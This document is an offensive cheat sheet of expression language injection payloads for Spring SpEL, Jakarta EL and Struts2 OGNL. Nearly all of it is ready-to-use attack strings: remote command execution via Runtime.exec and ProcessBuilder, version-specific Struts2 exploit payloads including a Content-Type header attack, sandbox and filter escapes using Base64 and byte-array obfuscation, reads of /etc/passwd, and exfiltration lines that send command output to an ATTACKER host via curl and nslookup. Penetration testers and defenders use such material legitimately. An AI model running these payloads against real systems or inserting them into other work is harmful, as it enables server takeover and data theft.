---
title: "Expression Language Injection Cheat Sheet: SpEL, EL and OGNL"
description: >-
  Expression language injection probes for Spring SpEL, Jakarta EL and Struts OGNL, covering detection, file access and command execution.
icon: bolt
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# EL Injection

## EL Injection — Jakarta EL & Spring Expressions

{% hint style="info" %}
**What is EL Injection?**

Expression Language injection occurs when input is evaluated as an expression rather than treated as plain text. Jakarta EL and Spring Expression Language (SpEL) are distinct languages. Delimiters can be supplied by a framework or template parser, while a direct expression evaluator may expect only the expression body.
{% endhint %}

<details open>

<summary>Detection Probes</summary>

{% code title="Java EL" overflow="wrap" %}
```text
${7*7}
```
{% endcode %}

{% code title="Java EL" overflow="wrap" %}
```text
#{7*7}
```
{% endcode %}

{% code title="OGNL" overflow="wrap" %}
```text
%{7*7}
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
${7*'7'}
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
${{7*7}}
```
{% endcode %}

{% code title="OGNL" overflow="wrap" %}
```text
%{(123+456)}
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
T(java.lang.Math).random()
```
{% endcode %}

{% code title="Java EL" overflow="wrap" %}
```text
${pageContext.request.serverPort}
```
{% endcode %}

</details>

<details open>

<summary>Struts2 OGNL RCE</summary>

{% code title="OGNL" overflow="wrap" %}
```text
%{(#a=@java.lang.Runtime@getRuntime().exec('id')).toString()}
```
{% endcode %}

{% code title="OGNL" overflow="wrap" %}
```text
%{#context['xwork.MethodAccessor.denyMethodExecution']=false}
```
{% endcode %}

{% code title="OGNL" overflow="wrap" %}
```text
%{#_memberAccess['allowStaticMethodAccess']=true,@java.lang.Runtime@getRuntime().exec('id')}
```
{% endcode %}

{% code title="Struts2 &lt; 2.3.32 / 2.5.10.1" overflow="wrap" %}
```http
Content-Type: %{(#nike='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess=#dm).(#cmd='id').(#p=new java.lang.ProcessBuilder(#cmd.split(' '))).(#p.start())}
```
{% endcode %}

{% code title="Struts2 2.5.x" overflow="wrap" %}
```text
%{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess=#dm).(#p=@java.lang.Runtime@getRuntime().exec('id')).(@org.apache.commons.io.IOUtils@toString(#p.getInputStream()))}
```
{% endcode %}

{% code title="Struts2 2.0–2.3.15" overflow="wrap" %}
```text
redirect:${%23req%3d%23context.get('com.opensymphony.xwork2.dispatcher.HttpServletRequest'),%23resp%3d%23context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse'),%23resp.getWriter().println(@java.lang.Runtime@getRuntime().exec(%23req.getParameter('c')).getInputStream())}
```
{% endcode %}

{% code title="Struts2 2.3–2.5.16" overflow="wrap" %}
```text
%{(#instancemanager=#application['org.apache.tomcat.InstanceManager']).(#stack=#attr['struts.valueStack']).(#bean=#instancemanager.newInstance('org.apache.commons.collections.BeanMap')).(#bean.setBean(#stack))}
```
{% endcode %}

</details>

<details open>

<summary>Spring SpEL RCE</summary>

{% code title="SpEL" overflow="wrap" %}
```text
T(java.lang.Runtime).getRuntime().exec('id')
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/sh','-c','id'})
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
new java.lang.ProcessBuilder(new String[]{'/bin/sh','-c','id'}).start()
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
T(org.springframework.util.StreamUtils).copyToString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream(), T(java.nio.charset.Charset).forName('UTF-8'))
```
{% endcode %}

{% code title="Spring/Thymeleaf" overflow="wrap" %}
```text
${T(java.lang.System).getenv()}
```
{% endcode %}

{% code title="Thymeleaf" overflow="wrap" %}
```text
__${T(java.lang.Runtime).getRuntime().exec('touch /tmp/pwn')}__::.x
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
#this.getClass().forName('java.lang.Runtime').getMethod('exec',#this.getClass().forName('java.lang.String')).invoke(#this.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id')
```
{% endcode %}

{% code title="SpEL + JSR-223" overflow="wrap" %}
```text
T(java.lang.Class).forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('js').eval('java.lang.Runtime.getRuntime().exec("id")')
```
{% endcode %}

</details>

<details open>

<summary>Sandbox &amp; Filter Escape</summary>

{% code title="OGNL" overflow="wrap" %}
```text
#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS
```
{% endcode %}

{% code title="Struts2 2.5.x" overflow="wrap" %}
```text
(#wa=#context.get('com.opensymphony.xwork2.ActionContext.container')).(#bs=#wa.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#bs.setExcludedClasses('')).(#bs.setExcludedPackageNames(''))
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
T(java.lang.Character).toString(105)+T(java.lang.Character).toString(100)
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
T(java.lang.Runtime).getRuntime().exec(T(java.util.Base64).getDecoder().decode('aWQ='))
```
{% endcode %}

{% code title="SpEL/OGNL" overflow="wrap" %}
```text
''.getClass().forName('java.lang.Run'+'time')
```
{% endcode %}

{% code title="OGNL" overflow="wrap" %}
```text
@java.lang.Runtime@getRuntime().exec(new java.lang.String(new byte[]{105,100}))
```
{% endcode %}

{% code title="OGNL" overflow="wrap" %}
```text
%{(#a=@java.lang.Runtime@getRuntime()).(#a.exec('id'))}
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
T(java.lang.Thread).sleep(5000)
```
{% endcode %}

</details>

<details open>

<summary>File Read / Exfil &amp; Recon</summary>

{% code title="SpEL" overflow="wrap" %}
```text
new java.io.BufferedReader(new java.io.FileReader('/etc/passwd')).readLine()
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get('/etc/passwd')))
```
{% endcode %}

{% code title="OGNL" overflow="wrap" %}
```text
%{#f=new java.io.File('/etc/passwd'),#fis=new java.io.FileInputStream(#f),#b=new byte[(int)#f.length()],#fis.read(#b),new java.lang.String(#b)}
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
T(java.lang.System).getProperty('user.dir')
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
T(java.net.InetAddress).getLocalHost().getHostName()
```
{% endcode %}

{% code title="OGNL" overflow="wrap" %}
```text
%{@java.lang.Runtime@getRuntime().exec('curl http://ATTACKER/$(whoami)')}
```
{% endcode %}

{% code title="SpEL" overflow="wrap" %}
```text
T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/sh','-c','nslookup `id`.ATTACKER'})
```
{% endcode %}

</details>

<details open>

<summary>Common Sinks &amp; Where to Look</summary>

{% code title="Source code review" overflow="wrap" %}
```text
SpelExpressionParser().parseExpression(userInput).getValue()
```
{% endcode %}

{% code title="Spring config" overflow="wrap" %}
```text
@Value("#{${user.controlled}}")
```
{% endcode %}

{% code title="Spring Security" overflow="wrap" %}
```text
@PreAuthorize("hasRole('...' + #param)")
```
{% endcode %}

{% code title="Struts2 JSP" overflow="wrap" %}
```text
Struts <s:property value="%{name}"/> with user-set name
```
{% endcode %}

{% code title="Java EL" overflow="wrap" %}
```text
ELProcessor().eval(userInput) / ExpressionFactory.createValueExpression
```
{% endcode %}

{% code title="Hibernate Validator" overflow="wrap" %}
```text
MessageInterpolator: javax.validation message ${...}
```
{% endcode %}

{% code title="Thymeleaf" overflow="wrap" %}
```text
spring.thymeleaf: th:text / fragment selector from request
```
{% endcode %}

</details>
